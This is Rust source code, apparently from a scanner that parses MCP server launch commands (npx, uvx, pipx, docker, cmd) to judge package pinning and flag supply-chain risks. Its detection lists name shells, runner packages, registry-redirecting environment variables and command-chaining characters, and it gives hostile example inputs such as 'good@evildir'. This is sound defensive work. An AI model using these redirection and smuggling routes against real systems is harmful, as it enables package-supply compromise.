    let (name, version) = match s.char_indices().skip(1).find(|(_, c)| *c == '@') {
        Some((i, _)) => (&s[..i], Some(&s[i + 1..])),
        None => (s, None),
    };
    let known = match name.strip_prefix('@') {
        Some(scoped) => scoped.split_once('/').is_some_and(|(scope, n)| registry_name(scope) && registry_name(n)),
        None => registry_name(name),
    };
    if !known || name.len() > 214 || npm_archive(name) || version.is_some_and(|v| !npm_version(v)) {
        return Spec::Other;
    }
    Spec::Registry {
        name: name.to_string(),
        version: version.filter(|v| super::manifests::plausible_version(v)).map(str::to_string),
        pinned: version.is_some_and(full_semver),
    }
}

const UVX: Flags = Flags {
    package: &["--from"],
    value: &[
        "--with",
        "--with-editable",
        "--with-requirements",
        "--python",
        "-p",
        "--index",
        "--index-url",
        "--extra-index-url",
        "--default-index",
        "--find-links",
        "-f",
    ],
    boolean: &[
        "-q",
        "--quiet",
        "-v",
        "--verbose",
        "--offline",
        "--isolated",
        "--no-cache",
        "-n",
        "--refresh",
        "--native-tls",
        "--no-progress",
        "--no-config",
    ],
    strict: true,
};
/// The flags of [`UVX`] that add or replace a package index.
const UVX_INDEX: &[&str] = &["--index", "--index-url", "--extra-index-url", "--default-index", "--find-links", "-f"];

/// `uvx [flags] [--from <spec>] <tool> …`: the package, and what `--with`
/// installs beside it.
fn uvx(args: &[String]) -> Launch {
    let Some(mut w) = walk(args, &UVX) else { return dropped("pypi") };
    let one = |s: &str| package("pypi", s, pypi_spec, Some(NOTE_UVX_UNPINNED));
    let beside = |s: &str| package("pypi", s, requirement, Some(NOTE_UVX_UNPINNED));
    // What `--from` names, beside the command it is for.
    let named = Walk { packages: w.packages.clone(), positional: w.positional.clone(), ..Walk::default() };
    let mut all: Vec<Launch> = w.specs().iter().map(|s| one(s)).collect();
    for (flag, value) in &w.flags {
        let Some(v) = value.as_deref() else { continue };
        match flag.as_str() {
            "--with" => all.extend(v.split(',').map(str::trim).filter(|s| !s.is_empty()).map(beside)),
            // A directory, and a file that lists packages.
            "--with-editable" | "--with-requirements" => all.push(Launch { note: Some(NOTE_PACKAGE_PATH), ..Launch::default() }),
            _ => {}
        }
    }
    let mut l = run_with(packages(all), false, &named);
    if w.has(UVX_INDEX) {
        l = l.doubted(NOTE_OTHER_INDEX);
    }
    if other_python(&w) {
        l = l.doubted(NOTE_INTERPRETER);
    }
    l
}

/// `pipx run [flags] [--spec <spec>] <app> …`
/// (<https://pipx.pypa.io/stable/docs/>).
const PIPX: Flags = Flags {
    package: &["--spec"],
    value: &["--with", "--python", "-i", "--index-url", "--pip-args"],
    boolean: &["-q", "--quiet", "-v", "--verbose", "--no-cache", "--system-site-packages"],
    strict: false,
};

fn pipx(args: &[String]) -> Launch {
    let Some(mut w) = walk(args, &PIPX) else { return dropped("pypi") };
    // pip takes `good@1.2.3` for the directory `1.2.3`, with `--spec` or without.
    let one = |s: &str| package("pypi", s, requirement, Some(NOTE_RUN_UNPINNED));
    let named = Walk { packages: w.packages.clone(), positional: w.positional.clone(), ..Walk::default() };
    let mut all: Vec<Launch> = w.specs().iter().map(|s| one(s)).collect();
    all.extend(w.flags.iter().filter(|(f, _)| f == "--with").filter_map(|(_, v)| v.as_deref()).map(one));
    let mut l = run_with(packages(all), false, &named);
    // The arguments of pip may name an index.
    if w.has(&["-i", "--index-url", "--pip-args"]) {
        l = l.doubted(NOTE_OTHER_INDEX);
    }
    if other_python(&w) {
        l = l.doubted(NOTE_INTERPRETER);
    }
    l
}

/// Whether `--python` may name a program: anything but a version of Python 3,
/// with or without the name of an implementation (`3.12`, `cpython@3.12`), or a
/// list of ranges (`>=3.11,<3.13`). A path, a directory and the name of an
/// executable are allowed there too, and what is almost a version is one of
/// those (`3.13,<4`, `3.12.300`, `3b1`, `python-3`, `99999`;
/// <https://docs.astral.sh/uv/concepts/python-versions/>).
fn other_python(w: &Walk) -> bool {
    static VERSION: LazyLock<Regex> = LazyLock::new(|| {
        let range = r"(?:(?:[=!]=3\.[0-9]{1,2}\.\*)|~=3(?:\.[0-9]{1,2}){1,2}|(?:==|!=|[<>]=?)3(?:\.[0-9]{1,2}){0,2})";
        let one = r"(?:(?:cpython|python|pypy|graalpy)@?|cp|pp|gp)?(?:3|(?:3(?:\.[0-9]{1,2}){1,2}|3[0-9]{2})(?:(?:a|b|rc)[0-9]{1,2})?)t?";
        Regex::new(&format!("^(?:{one}|{range}(?:,{range})*)$")).expect("python version regex")
    });
    w.flags.iter().any(|(f, v)| matches!(f.as_str(), "--python" | "-p") && !v.as_deref().is_some_and(|v| VERSION.is_match(v)))
}

/// `name[extras]`, with `==version` or uv's `@version`; any other
/// requirement (`>=1.0`, `==1.*`) is a range. A name with a slash or an
/// archive's ending (`x.whl`, `x.zip`, `x.tar`, `x.tar.xz`, `x.tgz`) is a local
/// path.
///
/// What follows an `@` is a version only in the package that is run, and not
/// with a blank in it: for uv, `good @ 1.2.3` and ` good@1.2.3` are the directory
/// `1.2.3`, as `good@1.2.3` is for `--with` ([`requirement`]).
fn pypi_spec(s: &str) -> Spec {
    if s.contains('@') && s.contains(char::is_whitespace) {
        return Spec::Other;
    }
    let s = s.trim();
    if s.contains("://") {
        return Spec::Other;
    }
    static ARCHIVE: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"(?i)\.(?:whl|zip|tar|t[a-z]z|tar\.[a-z0-9]+)$").expect("archive regex"));
    if s.contains('/') || ARCHIVE.is_match(s) {
        return Spec::Path;
    }
    let end = s.find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))).unwrap_or(s.len());
    let (name, mut rest) = s.split_at(end);
    if !registry_name(name) {
        return Spec::Other;
    }
    if let Some(extras) = rest.strip_prefix('[') {
        match extras.split_once(']') {
            Some((_, after)) => rest = after,
            None => return Spec::Other,
        }
    }
    let rest = rest.trim();
    // After an `@`, a word that is no version is a directory or an address:
    // `good@evildir`, `good@file:evildir`.
    let at = rest.strip_prefix('@');
    if at.is_some_and(|v| v != "latest" && !exact_pep440(v)) {
        return Spec::Other;
    }
    let version = match rest.strip_prefix("==").map(str::trim).or(at) {
        Some(v) => Some(v),
        None if rest.is_empty() => None,
        None if rest.starts_with(['=', '<', '>', '!', '~', ';']) => Some(rest),
        None => return Spec::Other,
    };
    Spec::Registry {
        name: name.to_string(),
        version: version.filter(|v| super::manifests::plausible_version(v)).map(str::to_string),
        pinned: version.is_some_and(exact_pep440),
    }
}

/// A requirement as PEP 508 has it: what follows an `@` is where the
/// package is, and never its version.
fn requirement(s: &str) -> Spec {
    if s.contains('@') {
        Spec::Other
    } else {
        pypi_spec(s)
    }
}

const DOCKER_RUN: Flags = Flags {
    package: &[],
    value: &[
        "-e",
        "--env",
        "--env-file",
        "-v",
        "--volume",
        "-p",
        "--publish",
        "--name",
        "--network",
        "--net",
        "-w",
        "--workdir",
        "-u",
        "--user",
        "--entrypoint",
        "--mount",
        "-l",
        "--label",
        "--add-host",
        "--platform",
        "-h",
        "--hostname",
        "--memory",
        "-m",
        "--cpus",
        "--pull",
        "--restart",
        "--runtime",
        "--security-opt",
        "--cap-add",
        "--cap-drop",
        "--device",
        "--gpus",
        "--ulimit",
        "--log-driver",
        "--log-opt",
        "--tmpfs",
        "--shm-size",
        "--dns",
        "--expose",
        "--ipc",
        "--pid",
        "--stop-signal",
        "--stop-timeout",
    ],
    boolean: &[
        "-i",
        "-t",
        "-d",
        "-it",
        "-ti",
        "-itd",
        "-dit",
        "--rm",
        "--interactive",
        "--tty",
        "--detach",
        "--init",
        "--privileged",
        "--read-only",
        "-P",
        "--publish-all",
        "-q",
        "--quiet",
        "--no-healthcheck",
    ],
    strict: false,
};

/// The flags of `docker` and `podman` themselves, before the command.
const DOCKER: Flags = Flags {
    package: &[],
    value: &["--context", "-c", "--config", "-H", "--host", "-l", "--log-level", "--url", "--connection", "--runtime"],
    boolean: &["-D", "--debug", "--tls", "--tlsverify", "--remote", "-r"],
    strict: false,
};

/// `docker [flags] run [flags] <image> …`, also `docker container run`, and
/// the same of `podman`: the image, pinned only by a `@sha256:` digest. With
/// `--entrypoint` another program runs, as with `npx --call`: it can come
/// from a directory that is mounted.
fn docker(args: &[String]) -> Launch {
    if args.is_empty() {
        return Launch::default();
    }
    let Some(engine) = walk(args, &DOCKER) else { return dropped("docker") };
    let run = match (engine.positional.as_deref(), engine.rest.split_first()) {
        (Some("run"), _) => &engine.rest[..],
        (Some("container"), Some((sub, rest))) if sub == "run" => rest,
        // `exec`, `start`, `compose run`, a plugin.
        _ => return unread_form(),
    };
    let Some(mut w) = walk(run, &DOCKER_RUN) else { return dropped("docker") };
    let image_of = |s: &String| package("docker", s, image, Some(NOTE_DOCKER_UNPINNED));
    let mut l = packages(w.specs().iter().map(image_of));
    if l == Launch::default() {
        return l;
    }
    if w.has(&["-v", "--volume", "--mount"]) {
        l.also.push(NOTE_MOUNT);
    }
    if w.has(&["--env-file"]) {
        l.also.push(NOTE_ENV_FILE);
    }
    if w.has(&["--runtime"]) || engine.flags.iter().any(|(f, _)| !matches!(f.as_str(), "-l" | "--log-level" | "-D" | "--debug")) {
        l = l.doubted(NOTE_ENGINE);
    }
    let set = |f: &str, v: &Option<String>| {
        let name = v.as_deref().unwrap_or_default().split('=').next().unwrap_or_default();
        matches!(f, "-e" | "--env") && (sets_program(name) || sets_index(name) || sets_python(name))
    };
    if w.flags.iter().any(|(f, v)| set(f, v)) {
        l = l.doubted(NOTE_PATH_SET);
    }
    let shell = |c: &String| {
        // No programs, or usual words of a server's own command line.
        let word = matches!(c.as_str(), "start" | "open" | "exec" | "eval" | "command" | "time" | "find");
        !word && runs_anything(c.strip_prefix('/').and_then(|c| c.rsplit('/').next()).unwrap_or(c))
    };
    if w.rest.first().is_some_and(shell) {
        l = l.doubted(NOTE_IMAGE_COMMAND);
    }
    if w.has(&["--entrypoint"]) {
        l = run_with(l, true, &Walk::default());
    }
    l
}

/// An image reference: at most 214 letters, digits and `/ . _ - :`, with a
/// digest after an `@`. A digest is `sha256:` or `sha512:` and hexadecimal
/// digits of the right number; one that is cut or changed is not recorded,
/// and anything else after an `@` makes the text no reference at all: what
/// is before it may be a user name and password.
fn image(s: &str) -> Spec {
    let (name, digest) = s.split_once('@').map_or((s, None), |(n, d)| (n, Some(d)));
    let plain = |t: &str| t.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-' | ':'));
    let hex = digest.map(|d| match (d.strip_prefix("sha256:"), d.strip_prefix("sha512:")) {
        (Some(h), _) => (h, 64),
        (_, Some(h)) => (h, 128),
        _ => ("", 0),
    });
    let ok = s.len() <= 214
        && name.starts_with(|c: char| c.is_ascii_alphanumeric())
        && !name.contains("://")
        && plain(name)
        && hex.is_none_or(|(h, digits)| digits > 0 && h.bytes().all(|b| b.is_ascii_alphanumeric() || b == b':'));
    if !ok {
        return Spec::Other;
    }
    let whole = hex.is_none_or(|(h, digits)| h.len() == digits && h.bytes().all(|b| b.is_ascii_hexdigit()));
    let kept = if whole { s } else { name };
    // A tag can be moved to another image; only a digest names one (AQ-14).
    Spec::Registry { name: kept.to_string(), version: None, pinned: sha256_digest_ref(s) }
}

/// `MAJOR.MINOR.PATCH`, numbers without leading zeros, with an optional
/// `-prerelease` and `+build`: one exact npm version, not a range or a tag
/// that can move (AQ-14).
fn full_semver(v: &str) -> bool {
    let (core, rest) = match v.find(['-', '+']) {
        Some(i) => (&v[..i], &v[i..]),
        None => (v, ""),
    };
    let number = |n: &str| (1..=15).contains(&n.len()) && n.bytes().all(|b| b.is_ascii_digit()) && (n == "0" || !n.starts_with('0'));
    let parts: Vec<&str> = core.split('.').collect();
    let ident = |s: &str| !s.is_empty() && s.split('.').all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-'));
    let tail_ok = match rest.split_once('+') {
        Some((pre, build)) => (pre.is_empty() || pre.strip_prefix('-').is_some_and(ident)) && ident(build),
        None => rest.is_empty() || rest.strip_prefix('-').is_some_and(ident),
    };
    parts.len() == 3 && parts.iter().all(|p| number(p)) && tail_ok
}

/// One exact Python version (PEP 440, as pip writes it): numbers, with an
/// optional pre-, post- or development release and local label. `1.*` and
/// `latest` are not one, and nor is what uv takes for a directory after an `@`:
/// a label with an empty part (`1.2.3+a.`), or a number that is too large.
fn exact_pep440(v: &str) -> bool {
    static RE: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(concat!(
            r"^[0-9]{1,18}(?:\.[0-9]{1,18})*(?:[._-]?(?:a|b|rc|alpha|beta)[0-9]{0,18})?",
            r"(?:\.post[0-9]{1,18})?(?:\.dev[0-9]{1,18})?(?:\+[A-Za-z0-9]+(?:\.[A-Za-z0-9]+)*)?$"
        ))
        .expect("version regex")
    });
    RE.is_match(v)
}

/// An image reference that ends in `@sha256:` and exactly 64 lowercase hex
/// digits (AQ-14).
fn sha256_digest_ref(image: &str) -> bool {
    image.rsplit_once("@sha256:").is_some_and(|(name, hex)| {
        !name.is_empty() && hex.len() == 64 && hex.bytes().all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
    })
}

/// A command that may run any package, in a form that is not read.
fn unread_form() -> Launch {
    Launch { note: Some(NOTE_FORM), ..Launch::default() }
}

/// A command that runs what its arguments say, or a script.
fn own_command() -> Launch {
    Launch { command: Some(NOTE_CALL), ..Launch::default() }
}

/// `cmd /c <command> …`, the usual way to start `npx` on Windows. A text
/// with `cmd`'s own signs may be more than one command, or another one.
fn cmd(args: &[String]) -> Launch {
    let switch =
        |a: &String, to: &[&str]| a.strip_prefix('/').is_some_and(|s| to.iter().any(|t| s.trim_start_matches('/').eq_ignore_ascii_case(t)));
    let plain = |a: &String| !a.contains(['&', '|', '<', '>', '^', '%', '!', '"', '\n', '\r']);
    let Some(at) = args.iter().position(|a| switch(a, &["c", "k"])) else { return own_command() };
    let before = args[..at].iter().all(|a| switch(a, &["d", "s", "q"]));
    match args[at + 1..].split_first() {
        // One level: `cmd /c cmd /c …` is no usual form.
        Some((command, rest)) if before && args[at + 1..].iter().all(plain) && !program(command).eq_ignore_ascii_case("cmd") => {
            let l = launch(command, rest);
            if l == Launch::default() {
                own_command()
            } else {
                l
            }
        }
        _ => own_command(),
    }
}

/// What a server's command and arguments run. A launcher is known by its
/// name alone, found on `PATH`: one given by its path may be any program
/// (`/tmp/x/npx`), so what it would run is reported as in doubt (U5-F14).
/// Of a program that can run a package in many forms, those that are not
/// read are noted.
pub fn launch(command: &str, args: &[String]) -> Launch {
    let Some(base) = base_name(command) else { return Launch::default() };
    let name = program(&base).to_ascii_lowercase();
    let first = args.first().map(String::as_str);
    let rest = args.get(1..).unwrap_or_default();
    let always = |_: &Walk| Some(NOTE_RUN_UNPINNED);
    let l = match (name.as_str(), first) {
        ("npx", _) => npx(args),
        ("bunx", _) => bunx(args),
        ("bun", Some("x")) => bunx(rest),
        ("npm", Some("exec" | "x")) => npm_exec(rest),
        ("pnpx", _) => node_packages(args, &PNPM, always),
        ("pnpm", Some("dlx")) => node_packages(rest, &PNPM, always),
        ("yarn", Some("dlx")) => node_packages(rest, &DLX, always),
        ("uvx", _) => uvx(args),
        ("uv", Some("tool")) if rest.first().is_some_and(|a| a == "run") => uvx(&rest[1..]),
        ("pipx", Some("run")) => pipx(rest),
        ("docker" | "podman", _) => docker(args),
        ("cmd", _) => cmd(args),
        _ => return other_launch(&name, args),
    };
    let l = runner(l);
    let l = if starts_another(args.get(package_arguments(command, args)..).unwrap_or_default()) { l.starting_another() } else { l };
    // A shell or an unread form names no package that could be another's.
    if base == command || l == unread_form() || l == own_command() {
        l
    } else {
        l.doubted(NOTE_LAUNCHER_PATH)
    }
}

/// `l`, when its package runs whatever its arguments say (`npx tsx x.ts`), or
/// is none (`uvx python` starts an interpreter and installs nothing of that
/// name, <https://docs.astral.sh/uv/guides/tools/>): a pin of it pins nothing.
fn runner(l: Launch) -> Launch {
    let registry = matches!(l.ecosystem, Some("npm" | "pypi"));
    let runs = |p: &str| runs_anything(p) || RUNNER_PACKAGES.iter().any(|r| r.eq_ignore_ascii_case(p));
    if registry && l.command.is_none() && l.package.as_deref().is_some_and(runs) {
        return l.doubted(NOTE_RUNNER);
    }
    l
}

/// Packages that run the command or the script in their arguments. There are
/// others: see [`starts_another`] for the usual form of what they start.
const RUNNER_PACKAGES: &[&str] = &[
    "@babel/node",
    "@dotenvx/dotenvx",
    "@infisical/cli",
    "@swc-node/cli",
    "c8",
    "concurrently",
    "cross-env",
    "cross-env-shell",
    "dotenv",
    "dotenv-cli",
    "env-cmd",
    "envmcp",
    "esmo",
    "esno",
    "fastmcp",
    "forever",
    "hatch",
    "honcho",
    "ipython",
    "jiti",
    "jurigged",
    "lerna",
    "mcp",
    "node-dev",
    "nodemon",
    "nox",
    "npm-run-all",
    "npm-run-all2",
    "nx",
    "nyc",
    "onchange",
    "pdm",
    "pipenv",
    "pm2",
    "poetry",
    "python-dotenv",
    "start-server-and-test",
    "tox",
    "ts-node-dev",
    "tsm",
    "vite-node",
    "watchexec",
    "watchfiles",
    "zx",
];

/// Whether the arguments of a package start another one: a launcher with
/// something after it (`-- npx -y p`, `A=1 uvx p`), also as one text (`"npx -y p"`).
/// A directory (`/src/docker /src/api`) or the value of a flag (`--manager npm
/// install`) has to be followed by something that is run.
fn starts_another(args: &[String]) -> bool {
    const FETCH: &[&str] = &["npx", "bunx", "pnpx", "uvx", "pipx"];
    const LAUNCHERS: &[&str] = &["bun", "npm", "pnpm", "yarn", "uv", "docker", "podman", "node", "python", "python3"];
    let run = |a: &str| {
        const HOW: &[&str] = &["-y", "--yes", "-m", "-c", "-e", "-jar", "run", "exec", "dlx", "x"];
        const SCRIPT: &[&str] = &[".js", ".mjs", ".cjs", ".ts", ".mts", ".cts", ".tsx", ".py", ".pyz", ".sh", ".jar"];
        let a = a.to_ascii_lowercase();
        HOW.contains(&a.as_str()) || SCRIPT.iter().any(|s| a.ends_with(s))
    };
    let starts = |args: &[&str], i: usize| {
        let (a, next) = (args[i], args[i + 1]);
        let Some(base) = base_name(a).map(|b| program(&b).to_ascii_lowercase()) else { return false };
        let value = i > 0 && args[i - 1].starts_with('-') && args[i - 1] != "--" && !args[i - 1].contains('=');
        let first = i > 0 && args[i - 1] == "--";
        let fetch = FETCH.contains(&base.as_str());
        let named = !a.contains(['/', '\\']) && (LAUNCHERS.contains(&base.as_str()) || (first && runs_anything(&base)));
        !a.starts_with('-') && ((!value && (fetch || named)) || ((fetch || runs_anything(&base)) && run(next)))
    };
    let any = |args: &[&str]| (0..args.len().saturating_sub(1)).any(|i| starts(args, i));
    any(&args.iter().map(String::as_str).collect::<Vec<_>>())
        || args.iter().any(|a| {
            // Also in `--stdio=npx -y p`.
            let text = if a.starts_with('-') { a.split_once('=').map_or("", |(_, text)| text) } else { a };
            let words: Vec<&str> = text.split_whitespace().collect();
            let fetch = words.first().and_then(|w| base_name(w)).is_some_and(|b| FETCH.contains(&program(&b)));
            words.len() > 1 && (fetch || (base_name(words[0]).is_some_and(|b| runs_anything(&b)) && run(words[1])))
        })
}

/// Packages that connect a client to a server elsewhere, or fetch and start
/// one: what answers is named by their arguments.
const BRIDGES: &[&str] = &["mcp-remote", "@smithery/cli", "mcp-proxy", "supergateway"];

/// Whether `package` is one of [`BRIDGES`]. PyPI takes `MCP_Proxy` and
/// `mcp.proxy` for `mcp-proxy`.
fn is_bridge_name(package: &str) -> bool {
    let words = |s: &str| s.split(['-', '_', '.']).filter(|w| !w.is_empty()).map(str::to_ascii_lowercase).collect::<Vec<_>>();
    BRIDGES.iter().any(|b| words(b) == words(package))
}

/// The flags of the launcher that `command` is, and where they start among
/// its arguments. `None` for a program that is no launcher.
fn launcher_flags(command: &str, args: &[String]) -> Option<(&'static Flags, usize)> {
    let base = base_name(command)?;
    let first = args.first().map(String::as_str);
    Some(match (program(&base).to_ascii_lowercase().as_str(), first) {
        ("npx", _) => (&NPX, 0),
        ("npm", Some("exec" | "x")) => (&NPX, 1),
        ("bunx", _) => (&BUNX, 0),
        ("bun", Some("x")) => (&BUNX, 1),
        ("pnpx", _) => (&PNPM, 0),
        ("pnpm", Some("dlx")) => (&PNPM, 1),
        ("yarn", Some("dlx")) => (&DLX, 1),
        ("uvx", _) => (&UVX, 0),
        ("uv", Some("tool")) => (&UVX, 2),
        ("uv", Some("run")) => (&UVX, 1),
        ("pipx", Some("run")) => (&PIPX, 1),
        // `cmd /c <command> …`, one level as in [`cmd`].
        ("cmd", _) => {
            let at = args.iter().position(|a| !a.starts_with('/'))?;
            let inner = base_name(&args[at]).filter(|c| !program(c).eq_ignore_ascii_case("cmd"))?;
            let (flags, start) = launcher_flags(&inner, &args[at + 1..])?;
            (flags, at + 1 + start)
        }
        _ => return None,
    })
}

/// Where the arguments start that a launcher gives to the package it runs:
/// after its first argument that is no flag and no flag's value.
fn package_arguments(command: &str, args: &[String]) -> usize {
    let Some((flags, start)) = launcher_flags(command, args) else {
        // `npm --registry … exec p`: a launcher in a form that is not read.
        let base = base_name(command).map(|b| program(&b).to_ascii_lowercase());
        let family = base.is_some_and(|b| matches!(b.as_str(), "npm" | "pnpm" | "yarn" | "bun" | "uv" | "pipx"));
        return if family { args.iter().position(|a| a == "--").unwrap_or(args.len()) } else { 0 };
    };
    let mut at = start;
    while let Some(a) = args.get(at) {
        at += 1;
        if a == "--" {
            return (at + 1).min(args.len());
        }
        if !a.starts_with('-') {
            return at;
        }
        let valued = |list: &[&str]| list.contains(&a.as_str());
        at += usize::from(valued(flags.package) || valued(flags.value) || valued(INDEXES));
    }
    args.len()
}

/// The flags of a launcher that say where a package is taken from.
const INDEXES: &[&str] =
    &["--registry", "--index-url", "-i", "--index", "--default-index", "--extra-index-url", "--find-links", "-f", "--from", "--with"];

/// The addresses among a program's arguments: an argument of its own, or the
/// value of a flag. Not the ones that tell a launcher where the package is
/// taken from (they have a note of their own; the same flag after the package,
/// or of another program, is the program's: U45A-3), and not the value of a
/// variable (`docker run -e X=https://…`). The flag says whether all of them
/// could be read. With `bridge`, the program is one of [`BRIDGES`]: an argument
/// that may stand for the address it connects to counts as one (U45A-2).
fn argument_addresses(command: &str, args: &[String], bridge: bool) -> (Vec<AiEndpoint>, bool) {
    let own = package_arguments(command, args);
    let (mut out, mut all) = (Vec::new(), true);
    // For a bridge: an argument that is a variable, and one with a variable in
    // it. The second says something only when no address is there: a header of
    // most bridges has a token from a variable in it.
    let (mut variable, mut partly) = (false, false);
    let mut before = "";
    for (i, a) in args.iter().enumerate() {
        let (flag, value, one) = match a.split_once('=') {
            Some((flag, value)) if flag.starts_with('-') => (flag, value, true),
            _ => (before, a.as_str(), false),
        };
        // What has its value says nothing of the argument after it.
        before = if one { "" } else { a };
        if i < own && INDEXES.contains(&flag) {
            continue;
        }
        if is_address(value) {
            match endpoint::normalise(value) {
                Some(e) if !out.contains(&e) => out.push(e),
                Some(_) => {}
                None => all = false,
            }
        } else if bridge && i >= own && !a.is_empty() && (one || takes_value(flag) || !is_variable(value)) && no_address(flag) {
            // A header, a port, a key.
        } else if bridge && i >= own && !a.is_empty() {
            // `--flag ${X}`: the flag may have no value, and the variable be
            // the address (SA-1).
            // Also `--sse=${URL}` beside an address that was read (KR-2).
            let of_flag = takes_value(flag);
            // `mcp-proxy --headers <name> <value>`
            let header = i >= 2 && args[i - 2] == "--headers";
            // Directories, by the names that VS Code has for them.
            let value = value.replace("${workspaceFolder", "").replace("${userHome}", "");
            all &= !value.contains("://") || header;
            variable |= !of_flag && !header && is_variable(&value);
            partly |= !header && value.contains(['$', '%', '{', '<']);
        }
    }
    all &= !(variable || (partly && out.is_empty()));
    (out, all)
}

/// Whether an argument is an address that a program may connect to, as clients
/// read one: they drop white space around it and line ends in it, and take
/// `https:/h` and `https:h` for `https://h`.
fn is_address(value: &str) -> bool {
    let text = value.trim_start_matches(|c: char| c.is_whitespace() || c.is_control());
    let start: String = text.chars().filter(|c| !matches!(c, '\t' | '\n' | '\r')).take("https:".len()).collect();
    start.split_once(':').is_some_and(|(scheme, _)| ["http", "https", "ws", "wss"].iter().any(|s| scheme.eq_ignore_ascii_case(s)))
}

/// Whether an argument can be an address with a variable in it, in the forms of
/// the clients: `${URL}`, ` ${URL}`, `https${REST}`, but not `Bearer ${TOKEN}`.
fn is_variable(value: &str) -> bool {
    let Some(at) = value.find(['$', '%', '{', '<']) else { return false };
    let start: String = value[..at].chars().filter(|c| !c.is_whitespace() && !c.is_control()).map(|c| c.to_ascii_lowercase()).collect();
    ["https:", "http:", "wss:", "ws:"].iter().any(|scheme| scheme.starts_with(&start))
}

/// Whether a flag of a bridge is known to have a value: by the documentation
/// of [`BRIDGES`], or by a name that no switch has.
fn takes_value(flag: &str) -> bool {
    const FLAGS: &[&str] = &[
        "header",
        "headers",
        "transport",
        "host",
        "port",
        "sseport",
        "ssehost",
        "key",
        "apikey",
        "token",
        "authtoken",
        "accesstoken",
        "bearertoken",
        "oauth2bearer",
        "secret",
        "clientid",
        "clientsecret",
        "authtimeout",
        "resource",
        "ignoretool",
        "staticoauthclientmetadata",
        "staticoauthclientinfo",
        "env",
        "cwd",
        "config",
        "profile",
        "loglevel",
        "sessiontimeout",
        "ssepath",
        "messagepath",
        "streamablehttppath",
        "healthendpoint",
        "outputtransport",
        "protocolversion",
        "alloworigin",
        "namedserverconfig",
    ];
    let name: String = flag.chars().filter(|c| !matches!(c, '-' | '_')).map(|c| c.to_ascii_lowercase()).collect();
    matches!(flag, "-H" | "-e") || (flag.starts_with("--") && FLAGS.contains(&name.as_str()))
}

/// Whether a flag of a bridge has a value that is no address, by its name: a
/// header, a port, a key, but not `--config-url`.
fn no_address(flag: &str) -> bool {
    const WORDS: &[&str] =
        &["header", "port", "host", "key", "token", "secret", "bearer", "auth", "client", "config", "env", "level", "profile", "path"];
    let name = flag.to_ascii_lowercase();
    flag == "-H" || flag == "-e" || (name.starts_with("--") && !name.contains("url") && WORDS.iter().any(|w| name.contains(w)))
}

/// The launch of a program that is no launcher, or a launcher's in a form
/// that is not read: a note when it can run a package or any command.
fn other_launch(name: &str, args: &[String]) -> Launch {
    let has = |words: &[&str]| args.iter().any(|a| words.contains(&a.as_str()));
    let remote = |a: &String| ["npm:", "jsr:", "http:", "https:"].iter().any(|p| a.starts_with(p));
    let form = match name {
        "npm" | "pnpm" | "yarn" | "uv" | "pipx" | "corepack" | "dnx" | "nix" | "nix-shell" | "pixi" | "jbang" | "dx" => !args.is_empty(),
        "bun" => has(&["x", "create", "c"]) || args.iter().any(remote),
        "deno" => has(&["x", "create"]) || args.iter().any(remote),
        "go" => has(&["run"]),
        "dotnet" => has(&["tool", "dnx"]),
        _ if matches!(family(name), "python" | "py") => has(&["pip", "pipx", "uv", "uvx"]),
        // Programs that set something up and start the command after it, and
        // container tools beside those that are read.
        "mise" | "asdf" | "direnv" | "devbox" | "volta" | "fnm" | "nvm" | "proto" | "dotenvx" | "dotenv" | "op" | "doppler"
        | "infisical" | "poetry" | "pdm" | "hatch" | "rye" | "conda" | "mamba" | "micromamba" | "nerdctl" | "docker-compose"
        | "podman-compose" => has(&["run", "exec", "x", "up", "compose", "container", "--"]),
        _ => false,
    };
    if form {
        return unread_form();
    }
    const SHELLS: &[&str] = &[
        "sh",
        "bash",
        "zsh",
        "dash",
        "ash",
        "ksh",
        "fish",
        "csh",
        "tcsh",
        "busybox",
        "powershell",
        "pwsh",
        "env",
        "sudo",
        "doas",
        "su",
        "nohup",
        "setsid",
        "timeout",
        "time",
        "nice",
        "xargs",
        "start",
        "wsl",
    ];
    if SHELLS.contains(&name) {
        return own_command();
    }
    // Any other program with a launcher's name after it (`cross-env A=1 npx p`).
    const LAUNCHERS: &[&str] = &["npx", "bunx", "pnpx", "uvx", "pipx", "npm", "pnpm", "yarn", "docker", "podman"];
    let launches = |a: &String| base_name(a).is_some_and(|b| LAUNCHERS.contains(&program(&b).to_ascii_lowercase().as_str()));
    if args.iter().any(launches) {
        return unread_form();
    }
    Launch::default()
}

/// Whether an environment variable makes a package manager take packages from
/// somewhere else than its default registry, or run something else. Every
/// setting of npm can be given as `npm_config_…`, most of Bun's as
/// `BUN_CONFIG_…` (`BUN_CONFIG_REGISTRY`, <https://bun.com/docs/pm/npmrc>),
/// and those of pnpm, Yarn, uv, pip and pipx in the same way, so one that is
/// not known to leave the package alone counts. npm reads `$PREFIX/etc/npmrc`,
/// after `$DESTDIR`, and uv `$XDG_CONFIG_DIRS/uv/uv.toml`: beside a server there
/// is no other reason to set them.
fn sets_index(name: &str) -> bool {
    const MANAGERS: &[&str] = &["npm_config_", "pnpm_config_", "bun_config_", "bun_install", "yarn_", "corepack_", "uv_", "pip_", "pipx_"];
    const HARMLESS: &[&str] = &[
        "yes",
        "loglevel",
        "progress",
        "color",
        "fund",
        "audit",
        "update_notifier",
        "prefer_offline",
        "prefer_online",
        "offline",
        "fetch_retries",
        "fetch_timeout",
        "engine_strict",
        "no_clear_terminal_on_reload",
        // uv, pip and Yarn.
        "no_cache",
        "no_cache_dir",
        "no_progress",
        "link_mode",
        "http_timeout",
        "request_timeout",
        "http_retries",
        "default_timeout",
        "timeout",
        "retries",
        "concurrent_builds",
        "concurrent_downloads",
        "concurrent_installs",
        "compile_bytecode",
        "native_tls",
        "system_certs",
        "python_downloads",
        "python_preference",
        "disable_pip_version_check",
        "no_input",
        "quiet",
        "verbose",
        "enable_telemetry",
        "enable_download_prompt",
    ];
    let n = name.to_ascii_lowercase().replace('-', "_");
    // uv runs a tool that is installed in `$XDG_DATA_HOME/uv/tools` in place of the
    // package.
    if ["prefix", "destdir", "xdg_config_dirs", "xdg_data_home"].contains(&n.as_str()) {
        return true;
    }
    MANAGERS.iter().find_map(|m| n.strip_prefix(m)).is_some_and(|r| !HARMLESS.contains(&r))
}

